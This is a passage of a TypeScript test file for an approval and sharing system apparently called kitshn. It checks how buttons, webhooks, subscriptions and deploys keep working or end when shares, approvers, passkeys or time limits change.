  for (const kind of ["button", "webhook"])
    scenario(
      `on: somebody on a share of one approver deploys the same recipe again, with a ${kind}`,
      async (f) => {
        await ready(f);
        await f.op("owner", "secrets.set", { cardId: "vault", key: "CI", value: "x", preview: false });
        const ci = {
          auth: { secretStore: { storeId: "vault", key: "CI" } },
          target: { kind: "collection", collection: "notes" },
        };
        const recipe =
          kind === "button" ? { ops: { lamp: kv } } : { collections: { notes: {} }, inbound: { ci } };
        const deploy = async () => {
          let answer = await plainDeploy(f, recipe, "kim");
          if (answer.askId) {
            const yes = {
              askId: answer.askId,
              answer: "approve",
              duration: "once",
              targetScope: "card",
              opScope: "op",
            };
            expect(await f.op("jo", "ask.answer", yes)).toMatchObject({ ok: true });
            answer = await plainDeploy(f, recipe, "kim");
          }
          return answer;
        };
        f.grant("garden", "kim", { asks: "jo" });
        f.flags.enabled = false;
        f.changed();
        const before = await deploy();
        expect(before, JSON.stringify(before)).toMatchObject({ ok: true });
        f.flags.enabled = true;
        f.changed();
        const after = await deploy();
        expect(after).toMatchObject({ ok: true });
      },
    );
  for (const on of [true, false])
    scenario(
      `${on ? "on" : "off"}: a deploy with a passkey login on a share that needs a passkey`,
      async (f) => {
        await ready(f);
        f.grant("garden", "kim", { needsPasskey: true });
        f.flags.enabled = on;
        f.changed();
        const input = {
          cardId,
          manifest: await manifestOf(FILES, { hostnames: [], active: { ops: { lamp: kv } } as never }),
        };
        const answer = await f.as(
          {
            verifier: "person",
            externalId: "kim@example.com",
            passkey: true,
            issuedAt: Math.floor(Date.now() / 1000),
          },
          "release.deploy",
          input,
        );
        expect(answer).toMatchObject({ ok: true });
      },
    );
  // A daemon from #1012 keeps `approval` of a hook and drops the one of a button. `release.confirm` compares digests.
  it("the version of a machine from #1012 is one that kitshn knows", () => {
    const hook = { target: { kind: "card", cardId: "m", path: "/in" }, grantedBy: "bot", approval: "r" };
    const lamp = { ...kv, grantedBy: "bot" };
    const config = { hooks: { hook }, ops: { lamp: { ...lamp, approval: "r" } } } as never;
    const machine = { hooks: { hook }, ops: { lamp } };
    expect(olderConfigs(config)).toContainEqual(machine);
  });
  scenario(
    "an approved button for service.apply works with the machine there, or nobody is asked",
    async (f) => {
      await ready(f);
      const workload = { driver: "service", hostnames: [] };
      putCard(f.sql, card("svc", { roomId: "garden", placeId: "box", capabilities: { workload } as never }));
      const ops = [{ name: "service.apply", mode: "call", level: "control" }];
      f.sites.plugins = [
        { plugin: "service", version: "3.0.0", external: false, capability: { workload: ["service"] }, ops },
      ];
      f.awake.add("box");
      f.restart();
      f.changed();
      const only = {
        ops: { apply: { cardId: "svc", op: "service.apply", fixedInput: { command: ["./run"] } } },
      };
      const asked = await set(f, only);
      if (!(await page(f, asked.askId)).includes("Button apply · Signed-in")) return;
      await both(f, asked.askId);
      expect(await set(f, only)).toMatchObject({ ok: true });
      const answer = await press(f, "owner", {}, "apply");
      expect(answer.message ?? "").not.toMatch(/does not work any more|reaches only the card/);
    },
  );

  scenario("nobody approves a button for what kitshn asks nobody about", async (f) => {
    await ready(f);
    for (const op of [
      "place.update",
      "cf-app.logs_live",
      "site.releases",
      "ssh-agent.identities",
      "compose.logs",
    ]) {
      // The request is only for the write. The button then rests on whoever set it up.
      const { askId } = await set(f, { ops: { x: { cardId: "app", op } } });
      expect(await page(f, askId), op).not.toContain("Button x · Signed-in");
    }
    expect([...CARD_OPERATIONS].filter(notAsked)).toEqual([]);
  });
  const group = (op: string) =>
    ["compose", "service"].includes(op.split(".")[0]!)
      ? "apps"
      : ["site", "jobs", "diagnostics"].includes(op.split(".")[0]!)
        ? "data"
        : ["github", "cf-app"].includes(op.split(".")[0]!)
          ? "outside"
          : "machine";
  for (const part of ["apps", "data", "outside", "machine"])
    scenario(`every operation of ${part} that people can approve gets past the button`, async (f) => {
      await ready(f);
      const names = [...CARD_OPERATIONS].filter((op) => opButtonOpProblem(op) === null && group(op) === part);
      const kinds = Object.keys(Object.groupBy(names, (op) => op.split(".")[0]!));
      const workload = (driver: string) =>
        ({ workload: { driver }, repo: { repo: "acme/shop", repoId: "777" } }) as never;
      putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: { name: "studio" } } }));
      putCard(f.sql, card("svc", { roomId: "garden", placeId: "box", capabilities: workload("service") }));
      putCard(f.sql, card("repo", { roomId: "garden", placeId: "box", capabilities: workload("compose") }));
      f.sites.plugins = kinds.map((plugin) => ({
        plugin,
        version: "3.0.0",
        external: false,
        capability: {
          workload: plugin === "service" ? ["service"] : plugin === "compose" ? ["compose"] : [],
        },
        ops: names
          .filter(
            (op) =>
              op.startsWith(plugin + ".") && !["site", "github", "jobs", "exec", "cf-app"].includes(plugin),
          )
          .map((name) => ({ name, mode: "call", level: OPERATION_LEVELS[name] })),
      }));
      f.awake.add("box");
      f.restart();
      f.changed();
      f.sql.exec("DELETE FROM jobs");
      putJob(f.sql, {
        id: "j1",
        kind: "action",
        cardId: "app",
        placeId: "box",
        caller: "jo",
        state: "running",
        summary: "x",
        createdAt: Date.now(),
      } as never);
      const key = "k".repeat(43);
      const on: Record<string, string> = {
        service: "svc",
        compose: "repo",
        github: "repo",
        "cf-app": "api",
        place: "box",
        ports: "app",
        localhost: "box",
        "ssh-agent": "box",
        exec: "box",
        beam: "box",
        files: "box",
        site: "panel",
        jobs: "app",
        diagnostics: "app",
      };
      const inputs: Record<string, object> = {
        "exec.ssh": { key, sshPublicKey: "ssh-ed25519 " + "A".repeat(68), user: "me" },
        "exec.forward": { key, port: 80 },
        "ports.connect": { key },
        "jobs.stop": { jobId: "j1" },
        "github.dispatch": { workflow: "a.yml" },
        "github.set_check_run": { name: "x", headSha: "a".repeat(40), status: "queued", sha: "a".repeat(40) },
        "github.delete_run_logs": { runId: "1", name: "x" },
        "site.kv_set": { key: "a", value: 1 },
        "site.kv_delete": { key: "a" },
        "site.kv_patch": { key: "a", patch: {}, value: {} },
      };
      for (const op of names) {
        const button = { cardId: on[op.split(".")[0]!] ?? "app", op, fixedInput: inputs[op] ?? {} };
        const id = await passed(f, () => set(f, { ops: { x: button } }));
        expect(await page(f, id), op).toContain("Button x · Signed-in");
        const answer = await Promise.race([
          press(f, "owner", {}, "x").catch(String),
          new Promise((resolve) => setTimeout(resolve, 300, "waits for the machine")),
        ]);
        expect(JSON.stringify(answer), op).not.toMatch(/does not work any more|reaches only/);
        await set(f, {}, "owner");
      }
    });
  for (const [what, later] of [
    ["the keys of its own card", { secrets: ["app"] }],
    ["the keys of another card", { secrets: ["vault"] }],
    ["another level", { level: "control" }],
  ] as const)
    scenario(`${what} end the button, and it stays ended when they go again`, async (f) => {
      await ready(f);
      await passed(f, () => set(f, { ops: { restart: act } }));
      const before = await press(f, "owner", {}, "restart");
      expect(before.message ?? "").not.toMatch(/does not work|reaches only/);
      actions(f, later);
      expect((await views(f))["button:restart"]).toMatchObject({ why: "share" });
      expect((await press(f, "owner", {}, "restart")).message).toMatch(/does not work any more|reaches only/);
      actions(f, {});
      expect((await views(f))["button:restart"]).toMatchObject({ why: "share" });
      expect((await press(f, "owner", {}, "restart")).message).toMatch(/does not work any more/);
      await passed(f, () => again(f, "button:restart"));
      expect((await press(f, "owner", {}, "restart")).message ?? "").not.toMatch(
        /does not work|reaches only/,
      );
    });
  scenario("other keys of the same card, a removed Action, and one that calls an address", async (f) => {
    await ready(f);
    actions(f, { secrets: ["app"] });
    const asked = await set(f, { ops: { restart: act } });
    await both(f, asked.askId);
    expect(await set(f, { ops: { restart: act } })).toMatchObject({ ok: true });
    actions(f, { secrets: ["app"], run: ["other"] });
    expect((await views(f))["button:restart"]).toBeNull();
    actions(f, { secrets: ["app", "vault"] });
    expect((await views(f))["button:restart"]).toMatchObject({ why: "share" });
    const http = (body: string) => ({
      run: undefined,
      kind: "http",
      url: "https://x.example.org/",
      method: "POST",
      body,
    });
    const put = (body: string) => {
      const { run: _run, ...rest } = http(body);
      const restart = { title: "Restart", level: "use", grantedBy: "owner", ...rest };
      const workload = { driver: "compose", hostname: "app.example.com" };
      putCard(
        f.sql,
        card("app", {
          roomId: "garden",
          placeId: "box",
          capabilities: { workload, actions: { restart } } as never,
        }),
      );
      f.changed();
    };
    put("{secret:A}");
    await set(f, {}, "owner");
    await passed(f, () => set(f, { ops: { restart: { ...act, fixedInput: {} } } }));
    expect((await views(f))["button:restart"]).toBeNull();
    put("{secret:B}");
    expect((await views(f))["button:restart"]).toMatchObject({ why: "share" });
    put("{secret:A}");
    expect((await views(f))["button:restart"]).toMatchObject({ why: "share" });
  });

  const ci = {
    auth: { secretStore: { storeId: "vault", key: "CI" } },
    target: { kind: "collection", collection: "notes" },
  };
  const recipes: Record<string, object> = {
    button: { ops: { lamp: kv } },
    action: { ops: { restart: act } },
    dispatch: { ops: { build: { cardId: "app", op: "github.dispatch", fixedInput: { workflow: "a.yml" } } } },
    webhook: { collections: { notes: {} }, inbound: { ci } },
    hook: { hooks: { out: { target: { kind: "external", urlStore: { storeId: "vault", key: "URL" } } } } },
  };
  const shares: Record<string, object> = {
    "one approver": { asks: "jo" },
    "a passkey": { needsPasskey: true },
    "a passkey and an approver": { asks: "jo", needsPasskey: true },
    "a limit in time": { endsAt: Date.now() + 40 * 60 * 60 * 1000 },
    "one approver and a limit in time": { asks: "jo", endsAt: Date.now() + 40 * 60 * 60 * 1000 },
    "only use": { level: "use" },
    "some operations": { ops: ["site.*", "release.*"] },
  };
  const deploys = async (f: Fixture, recipe: object, tag: string) => {
    const files = { ...FILES, "tag.txt": tag };
    const manifest = await manifestOf(files, { hostnames: [], active: recipe as never });
    const as = (name: string, input: unknown) =>
      f.as(
        {
          verifier: "person",
          externalId: "kim@example.com",
          passkey: true,
          issuedAt: Math.floor(Date.now() / 1000),
        },
        name,
        input,
      );
    const send = () => as("release.deploy", { cardId, manifest });
    let answer = await send();
    if (answer.askId && !answer.identityRequest) {
      const yes = {
        askId: answer.askId,
        answer: "approve",
        duration: "once",
        targetScope: "card",
        opScope: "op",
      };
      const given = await f.op("jo", "ask.answer", yes);
      if (!given.ok) return "answer " + JSON.stringify(given.error);
      answer = await send();
    }
    if (!answer.ok) return `${answer.error?.code}: ${answer.error?.message}`;
    const { revision } = answer.data;
    await f.upload(revision, files, "kim");
    const live = await as("release.activate", { cardId, revision, manifest });
    return live.ok ? "live" : `activate ${live.error?.code}: ${live.error?.message}`;
  };
  const keys = async (f: Fixture) => {
    for (const [key, value] of Object.entries({ CI: "x", URL: "https://hooks.example.org/x" }))
      await f.op("owner", "secrets.set", { cardId: "vault", key, value, preview: false });
  };
  for (const [share, more] of Object.entries(shares))
    scenario(`${share}: the same with the feature on and off, twice, and from before`, async (f) => {
      await ready(f);
      await keys(f);
      f.grant("garden", "kim", more);
      f.grant("app", "kim", { targetKind: "card", level: "view" });
      const out: Record<string, string[]> = {};
      for (const [name, recipe] of Object.entries(recipes)) {
        const row: string[] = [];
        for (const [at, on] of [
          [1, false],
          [2, true],
          [3, true],
        ] as const) {
          f.flags.enabled = on;
          f.changed();
          row.push(await deploys(f, recipe, `${name}${at}`));
        }
        out[name] = row;
        await set(f, {}, "owner");
        // New, with the feature on.
        row.push(await deploys(f, recipe, `${name}4`));
        await set(f, {}, "owner");
      }
      for (const [name, row] of Object.entries(out))
        expect(new Set(row).size, name + JSON.stringify(row)).toBe(1);
    });
});

describe("each entry of a request ends for itself", () => {
  const A = "a".repeat(40);
  const wake = { on: "place.wake", where: { subject: "box" } };
  const fn = (name: string, more: object = {}) => ({
    ...wake,
    runOn: "studio",
    handler: { kind: "recipe", repo: "shop", export: name, revision: A },
    recipe: { source: "acme/shop", name },
    ...more,
  });
  const ready = async (f: Fixture, keys: object = {}) => {
    vi.spyOn(ConnectBridge.prototype, "osUser").mockReturnValue("dana");
    vi.spyOn(ConnectBridge.prototype, "takesRuns").mockReturnValue(true);
    machineOf(f);
    const repo = { owner: "acme", name: "shop", slug: "shop", repoId: "777", defaultBranch: "main" };
    putCard(f.sql, card("shop", { roomId: "garden", capabilities: { repo } as never }));
    putRoom(f.sql, { id: "attic", name: "Attic", parentRoomId: null });
    putCard(f.sql, card("vault", { roomId: "attic" }));
    f.awake.add("box");
    f.restart();
    await f.op("owner", "values.set", { cardId: "vault", key: "K", value: "v", preview: false });
    f.grant("attic", "jo", { id: "jo-attic" });
    f.shareAll([{ id: "keys", targetKind: "room", targetId: "attic", requirements: TWO, ...keys }]);
    f.changed();
  };
  const replace = async (f: Fixture, specs: readonly object[], who = "bot") =>
    f.op(who, "subscriptions.replace", {
      source: "acme/shop",
      expected: (await f.op(who, "subscriptions.list", {})).data.subscriptions.map(
        ({ id, version }: any) => ({ id, version }),
      ),
      keep: [],
      specs,
    });
  const deployed = async (f: Fixture, specs: readonly object[], who = ["owner", "jo"]) => {
    const asked = await replace(f, specs);
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    for (const each of who) await f.approve(each, asked.askId);
    const done = await replace(f, specs);
    expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
    return asked.askId!;
  };
  const TWOOF = [fn("check"), fn("release", { secrets: ["vault"] })];
  const list = async (f: Fixture) => (await f.op("owner", "subscriptions.list", {})).data.subscriptions;
  const ended = async (f: Fixture) =>
    Object.fromEntries(
      (await list(f)).map((each: any) => [each.spec.recipe.name, each.approval?.ended?.why ?? null]),
    );
  const stands = (f: Fixture, request: string) =>
    JSON.parse(
      f.sql.exec("SELECT projection FROM request_operation_refs WHERE parent=?", request).one()[
        "projection"
      ] as string,
    ).stands as { name: string; part?: object; ended?: object }[];
  const partOf = (f: Fixture, name: string) =>
    "event:" +
    f
      .events()
      .allSubscriptions()
      .find(({ spec }) => spec.recipe!.name === name)!.id;
  const holds = (f: Fixture, request: string, name: string) =>
    f.sessionHolds({ request, part: partOf(f, name) }, Date.now());
  let n = 0;
  const claims = async (f: Fixture) => {
    f.hears({ id: `z-${++n}`, type: "place.wake", subject: "box", data: { placeId: "box" } });
    const names: string[] = [];
    for (let i = 0; i < 4; i++) {
      const { data } = await f.as({ verifier: "place", externalId: "box" }, "deliveries.claim", {
        pinnedRecipes: true,
      });
      if (!data?.delivery) break;
      names.push(data.delivery.handler.export);
    }
    return names.toSorted();
  };
  const edit = (f: Fixture, more: object) =>
    f.shareAll([{ id: "keys", targetKind: "room", targetId: "attic", requirements: TWO, ...more }]);

  const only: Readonly<Record<string, readonly [(f: Fixture) => unknown, ((f: Fixture) => unknown)?]>> = {
    "the share of the caller goes": [
      (f) => f.sql.exec("DELETE FROM wires WHERE id='keys'"),
      (f) => edit(f, {}),
    ],
    "the share of an approver goes": [
      (f) => f.sql.exec("DELETE FROM wires WHERE id='jo-attic'"),
      (f) => f.grant("attic", "jo", { id: "jo-attic" }),
    ],
    "the share of an approver shrinks": [
      (f) => f.grant("attic", "jo", { id: "jo-attic", level: "view" }),
      (f) => f.grant("attic", "jo", { id: "jo-attic" }),
    ],
    "one approval more": [(f) => edit(f, { requirements: [...TWO, approval("kim")] }), (f) => edit(f, {})],
    "one approval less": [(f) => edit(f, { requirements: [approval("owner")] }), (f) => edit(f, {})],
    "no approval any more": [(f) => edit(f, { requirements: [] }), (f) => edit(f, {})],
    "another share with the same rights": [
      (f) => {
        f.sql.exec("DELETE FROM wires WHERE id='keys'");
        edit(f, { id: "keys2" });
      },
    ],
    "the share shrinks": [(f) => edit(f, { level: "view" }), (f) => edit(f, {})],
    "the share gets an end": [(f) => edit(f, { endsAt: Date.now() + HOUR }), (f) => edit(f, {})],
    "the card leaves the Room": [
      (f) => putCard(f.sql, card("vault", { roomId: "shed" })),
      (f) => putCard(f.sql, card("vault", { roomId: "attic" })),
    ],
  };
  for (const [what, [change, undo]] of Object.entries(only))
    scenario(`only what rests on it ends: ${what}`, async (f) => {
      await ready(f);
      const request = await deployed(f, TWOOF);
      expect(stands(f, request).every(({ part }) => part !== undefined)).toBe(true);
      expect([holds(f, request, "check"), holds(f, request, "release")]).toEqual([true, true]);
      await change(f);
      // Before kitshn looks.
      expect.soft([holds(f, request, "check"), holds(f, request, "release")]).toEqual([true, false]);
      expect.soft(await claims(f)).toEqual(["check"]);
      f.changed();
      expect.soft(await ended(f)).toEqual({ check: null, release: "share" });
      if (undo) {
        await undo(f);
        f.changed();
        expect.soft(await ended(f)).toEqual({ check: null, release: "share" });
        expect.soft(await claims(f)).toEqual(["check"]);
      }
    });

  const every: Readonly<Record<string, (f: Fixture) => unknown>> = {
    "an approver leaves": (f) => f.sql.exec("DELETE FROM wires WHERE who='jo'"),
    "the caller is another login": (f) =>
      putMember(f.sql, { kind: "leaf", id: "bot", verifier: "token", externalId: "bot-2", body: {} }),
    "an approver is another login": (f) =>
      putMember(f.sql, { kind: "leaf", id: "jo", verifier: "person", externalId: "x@example.com", body: {} }),
    "the share of the machine": (f) => f.unshare(),
  };
  for (const [what, change] of Object.entries(every))
    scenario(`all end: ${what}`, async (f) => {
      await ready(f);
      const request = await deployed(f, TWOOF);
      await change(f);
      expect.soft([holds(f, request, "check"), holds(f, request, "release")]).toEqual([false, false]);
      f.changed();
      const by = f.sql.exec("SELECT projection FROM request_operation_refs WHERE parent=?", request).one()[
        "projection"
      ] as string;
      const all = JSON.parse(by);
      expect
        .soft(all.standsUntil !== undefined || all.stands.every(({ ended }: any) => ended?.why === "share"))
        .toBe(true);
    });

  scenario("a grant that runs out ends only what rests on it, for the caller", async (f) => {
    await ready(f, { endsAt: Date.now() + HOUR });
    const request = await deployed(f, TWOOF);
    f.advance(2 * HOUR);
    expect([holds(f, request, "check"), holds(f, request, "release")]).toEqual([true, false]);
    expect(await claims(f)).toEqual(["check"]);
    f.changed();
    expect(await ended(f)).toEqual({ check: null, release: "share" });
  });
  scenario("a grant that runs out ends only what rests on it, for an approver", async (f) => {
    await ready(f);
    f.grant("attic", "jo", { id: "jo-attic", endsAt: Date.now() + HOUR });
    f.changed();
    const request = await deployed(f, TWOOF);
    f.advance(2 * HOUR);
    expect([holds(f, request, "check"), holds(f, request, "release")]).toEqual([true, false]);
    f.changed();
    expect(await ended(f)).toEqual({ check: null, release: "share" });
  });

  const team = (f: Fixture, id: string, people: readonly string[]) => {
    putMember(f.sql, { kind: "set", id, source: "manual", body: { name: id } } as never);
    for (const each of people) addMemberEdge(f.sql, id, each);
  };
  scenario("groups: another member of the group, who approved nothing, leaves", async (f) => {
    await ready(f);
    team(f, "keepers", ["jo", "kim"]);
    f.grant("attic", "kim", { id: "kim-attic" });
    f.grant("garden", "kim", { id: "kim-garden" });
    edit(f, { requirements: [approval("owner"), approval("keepers")] });
    f.share([approval("owner"), approval("keepers")]);
    f.changed();
    await deployed(f, TWOOF);
    f.sql.exec("DELETE FROM member_edges WHERE member_id='kim'");
    f.changed();
    expect(await ended(f)).toEqual({ check: null, release: null });
    f.sql.exec("DELETE FROM member_edges WHERE member_id='jo'");
    f.changed();
    expect(await ended(f)).toEqual({ check: "share", release: "share" });
  });
  scenario("somebody who approved only the other entry loses what this one needs", async (f) => {
    await ready(f);
    // Each entry has an approver of its own, and kim could have approved both.
    team(f, "keepers", ["jo", "kim"]);
    f.grant("garden", "kim", { id: "kim-garden" });
    f.grant("attic", "kim", { id: "kim-attic" });
    f.share([approval("owner"), approval("keepers")]);
    edit(f, { requirements: [approval("owner"), approval("kim")] });
    f.changed();
    const asked = await replace(f, TWOOF);
    for (const [who, label] of [
      ["jo", "keepers"],
      ["kim", "kim"],
      ["owner", "owner"],
    ] as const) {
      const { rows } = (await f.view(who, asked.askId!))!;
      const row = rows.find((each) => each.label === label && each.actions.includes("approve"));
      expect(row, JSON.stringify([who, rows])).toBeDefined();
      const response = { requestId: asked.askId, rowId: row!.id, nonce: row!.nonce, action: "approve" };
      await f.identity(who, "respond", { response });
    }
    expect(await replace(f, TWOOF)).toMatchObject({ ok: true });
    // `check` rests on the yes of jo. kim only said yes to the keys.
    f.sql.exec("DELETE FROM wires WHERE id='kim-garden'");
    f.changed();
    expect((await ended(f))["check"]).toBeNull();
  });

  // ── the note ──
  const writesOf = (f: Fixture, work: () => void) => {
    const count = () => f.sql.exec("SELECT total_changes() AS n").one()["n"] as number;
    const before = count();
    work();
    return count() - before;
  };
  const forget = (f: Fixture, request: string) =>
    f.sql.exec(
      "UPDATE request_operation_refs SET projection=json_remove(projection,'$.stands[0].part','$.stands[1].part') WHERE parent=?",
      request,
    );
  scenario("the first look notes once, and later looks, checks and reads write nothing", async (f) => {
    await ready(f);
    const request = await deployed(f, TWOOF);
    const first = JSON.stringify(stands(f, request));
    expect(writesOf(f, () => void f.readsToEnd())).toBe(0);
    expect(writesOf(f, () => void holds(f, request, "check"))).toBe(0);
    forget(f, request);
    expect(writesOf(f, () => void holds(f, request, "check"))).toBe(0);
    await ended(f);
    expect(stands(f, request).some(({ part }) => part)).toBe(false);
    expect(writesOf(f, () => void f.readsToEnd())).toBe(1);
    expect(JSON.stringify(stands(f, request))).toBe(first);
  });
  scenario(
    "from before the update, in good order: noted at the first look, also after a restart",
    async (f) => {
      await ready(f);
      const request = await deployed(f, TWOOF);
      forget(f, request);
      f.restart();
      f.changed();
      expect(stands(f, request).every(({ part }) => part)).toBe(true);
      f.sql.exec("DELETE FROM wires WHERE id='keys'");
      f.changed();
      expect(await ended(f)).toEqual({ check: null, release: "share" });
    },
  );
  scenario("from before the update, a share changed before the first look: all end, for good", async (f) => {
    await ready(f);
    const request = await deployed(f, TWOOF);
    forget(f, request);
    f.sql.exec("DELETE FROM wires WHERE id='keys'");
    expect([holds(f, request, "check"), holds(f, request, "release")]).toEqual([false, false]);
    expect(await claims(f)).toEqual([]);
    f.restart();
    f.changed();
    expect(await ended(f)).toEqual({ check: "share", release: "share" });
    edit(f, {});
    f.changed();
    expect(await ended(f)).toEqual({ check: "share", release: "share" });
    expect(await claims(f)).toEqual([]);
  });
  scenario("from before the update, one ended by hand, then all of them", async (f) => {
    await ready(f);
    const request = await deployed(f, TWOOF);
    forget(f, request);
    f.sql.exec(
      `UPDATE request_operation_refs SET projection=json_set(projection,'$.stands[0].ended',json('{"at":1,"why":"end","by":"jo"}')) WHERE parent=?`,
      request,
    );
    f.changed();
    const all = stands(f, request);
    expect(all[0]!.part).toBeUndefined();
    expect(all[1]!.part).toBeDefined();
    f.sql.exec(
      `UPDATE request_operation_refs SET projection=json_set(projection,'$.standsUntil',json('{"at":1,"why":"share"}')) WHERE parent=?`,
      request,
    );
    f.changed();
    expect(new Set(Object.values(await ended(f)))).toEqual(new Set(["end", "share"]));
    expect(await claims(f)).toEqual([]);
  });
  scenario("a share changes between the last approval and the start", async (f) => {
    await ready(f);
    const asked = await replace(f, TWOOF);
    await both(f, asked.askId);
    f.sql.exec("DELETE FROM wires WHERE id='keys'");
    f.changed();
    expect((await replace(f, TWOOF)).ok).toBe(false);
    expect(await list(f)).toEqual([]);
  });
  scenario("End on one of them, and then the share of the other one goes", async (f) => {
    await ready(f);
    await deployed(f, TWOOF);
    const id = partOf(f, "check").slice("event:".length);
    expect(await f.op("jo", "subscriptions.end", { subscriptionId: id })).toMatchObject({ ok: true });
    expect(await claims(f)).toEqual(["release"]);
    f.sql.exec("DELETE FROM wires WHERE id='keys'");
    f.changed();
    expect(await ended(f)).toEqual({ check: "end", release: "share" });
  });
  scenario("a Pause ends them all, after the note too", async (f) => {
    await ready(f);
    const request = await deployed(f, TWOOF);
    f.pause(true);
    expect([holds(f, request, "check"), holds(f, request, "release")]).toEqual([false, false]);
    f.changed();
    f.pause(false);
    f.changed();
    expect(await ended(f)).toEqual({ check: "pause", release: "pause" });
  });
  scenario("while the feature is off, nothing runs", async (f) => {
    await ready(f);
    const request = await deployed(f, TWOOF);
    f.flags.enabled = false;
    expect(holds(f, request, "check")).toBe(false);
    expect(await claims(f)).toEqual([]);
  });

  // ── a run that goes on ──
  scenario("keys that a run reads late: the one that stays gets them, the other does not", async (f) => {
    await ready(f);
    putCard(f.sql, card("safe", { roomId: "garden" }));
    await f.op("owner", "values.set", { cardId: "safe", key: "S", value: "s", preview: false });
    f.changed();
    await deployed(f, [
      fn("check", { secrets: ["safe"], handler: { kind: "command", run: "check" } }),
      fn("release", { secrets: ["vault"], handler: { kind: "command", run: "release" } }),
    ]);
    f.hears({ id: "late", type: "place.wake", subject: "box", data: { placeId: "box" } });
    const box = { verifier: "place", externalId: "box" };
    const runs: any[] = [];
    for (let i = 0; i < 2; i++)
      runs.push((await f.as(box, "deliveries.claim", { pinnedRecipes: true })).data.delivery);
    const reads = async () => {
      const all: Record<string, unknown> = {};
      for (const { deliveryId, attempt, handler } of runs) {
        const answer = await f.as(box, "deliveries.credentials", { deliveryId, attempt });
        all[handler.run] = answer.data?.secrets ?? answer.error?.message;
      }
      return all;
    };
    expect(await reads()).toMatchObject({ check: { S: "s" }, release: { K: "v" } });
    f.sql.exec("DELETE FROM wires WHERE id='keys'");
    const before = await reads();
    f.changed();
    const after = await reads();
    for (const each of [before, after])
      expect(each).toEqual({ check: { S: "s" }, release: expect.stringContaining("approvals ended") });
  });

  // ── the grace of a check that fails ──
  it("a healthy entry cannot renew the grace of a failing one of the same request", async () => {
    vi.spyOn(console, "error").mockImplementation(() => {});
    const waits: Promise<unknown>[] = [];
    const prepare = vi.fn().mockRejectedValue(Error("Cloudflare is away"));
    const answer = ({ part }: RunsOn) => {
      if (part === "good") return true;
      throw Error("not known");
    };
    const instance = Object.assign(Object.create(ProductionKitshnV3.prototype), {
      holdsFailed: new Map(),
      ctx: { waitUntil: (work: Promise<unknown>) => waits.push(work) },
      deployRequests: () => ({ holds: answer, prepare }),
      endLooks: () => {},
      pushGrants: () => {},
    }) as { sessionHolds: Holds };
    const asks1 = (part: string) => instance.sessionHolds({ request: "r", part }, 1);
    expect(asks1("bad")).toBe(true);
    const later: boolean[] = [];
    for (let push = 0; push < 5; push++) {
      await waits.at(-1);
      expect(asks1("good")).toBe(true);
      later.push(asks1("bad"));
    }
    expect(later).toEqual([false, false, false, false, false]);
    expect(prepare).toHaveBeenCalledTimes(1);
  });

  scenario("what waits is dropped for the one that ended, and its commit says so", async (f) => {
    await ready(f);
    const tagged = { on: "github.tagged", where: { subject: "shop", match: { tag: "v*" } } };
    await deployed(f, [fn("check", tagged), fn("release", { ...tagged, secrets: ["vault"] })]);
    const data = { repo: "acme/shop", repoId: "777", tag: "v1", sha: A };
    f.hears({ id: "t1", type: "github.tagged", subject: "shop", data });
    f.sql.exec("DELETE FROM wires WHERE id='keys'");
    f.changed();
    const rows = f.sql.exec("SELECT id, state FROM deliveries").toArray();
    expect(rows).toHaveLength(2);
    expect(new Set(rows.map(({ state }) => state))).toEqual(new Set(["dropped", "pending"]));
    const view = (state: string) =>
      checkView(f.sql, rows.find((each) => each["state"] === state)!["id"] as string);
    expect(view("dropped")).toEqual({ title: "Its approvals ended" });
    expect(JSON.stringify(view("pending"))).not.toContain("approvals ended");
  });

  // ── a deploy ──
  const DEPLOY = { releaseTag: "r-2", previousReleaseTag: null, commit: null, imageDigest: null };
  const live = {
    kind: "exit",
    code: 0,
    signal: null,
    deploy: { ...DEPLOY, strategy: "recreate", slot: null, retainedReleases: ["r-2"] },
  };
  const backup = { title: "Backup", level: "control", run: ["restic", "backup"], schedule: "0 3 * * *" };
  /** The app, its machine and the keys, each with a share of its own. */
  const app = async (f: Fixture) => {
    await ready(f);
    vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue({ pid: 1 });
    const repo = { owner: "acme", name: "shop", slug: "shop", repoId: "777", defaultBranch: "main" };
    const workload = { driver: "compose", hostname: "app.example.com" };
    putCard(
      f.sql,
      card("app", { roomId: "garden", placeId: "box", capabilities: { workload, repo } as never }),
    );
    f.unshare();
    f.shareAll(
      ["app", "box", "shop"].map((id) => ({
        id: `on-${id}`,
        targetKind: "card",
        targetId: id,
        requirements: TWO,
      })),
    );
    f.restart();
    f.changed();
  };
  const run = (name: string, more: object = {}) =>
    fn(name, { handler: { kind: "command", run: name }, ...more });
  const ALL = [run("check"), run("release", { secrets: ["vault"] })];
  const send = (f: Fixture, specs: readonly object[] = ALL, actions: object = { backup }, digest = "a") =>
    f.deployApp(digest, {}, { actions, subscriptions: { source: "acme/shop", specs } });
  const begun = async (f: Fixture, specs?: readonly object[], actions?: object) => {
    const asked = await send(f, specs, actions);
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    const done = await send(f, specs, actions);
    expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
    return { request: asked.askId!, data: done.data };
  };
  const finish = async (f: Fixture, jobId: string, end: object = live) => {
    f.report(jobId, { kind: "start" });
    f.report(jobId, end as never);
    await new Promise((resolve) => setTimeout(resolve, 20));
  };
  const actionEnd = async (f: Fixture) => {
    const { data } = await f.op("owner", "actions.schedules", { cardId: "app" });
    const row = data.schedules.find((each: any) => each.actionName === "backup");
    return row === undefined ? "not there" : (row.approval?.ended?.why ?? null);
  };
  const without = (f: Fixture, id: string) => {
    f.sql.exec("DELETE FROM wires WHERE id=?", id);
    f.changed();
  };
  const back = (f: Fixture, id: string) => {
    f.shareAll([{ id: `on-${id}`, targetKind: "card", targetId: id, requirements: TWO }]);
    f.changed();
  };

  scenario("an Action needs control of its own card, so it ends with the share of the app", async (f) => {
    await app(f);
    const { data } = await begun(f);
    expect(await f.opens(data)).toMatchObject({ ok: true });
    await finish(f, data.jobId);
    expect([await ended(f), await actionEnd(f)]).toEqual([{ check: null, release: null }, null]);
    without(f, "on-app");
    expect.soft(await ended(f)).toEqual({ check: null, release: null });
    expect.soft(await actionEnd(f)).toBe("share");
  });
  for (const looks of [true, false])
    scenario(`the share of the app goes before the machine opens it, ${looks ? "" : "un"}seen`, async (f) => {
      await app(f);
      const { data } = await begun(f);
      f.sql.exec("DELETE FROM wires WHERE id='on-app'");
      if (looks) f.changed();
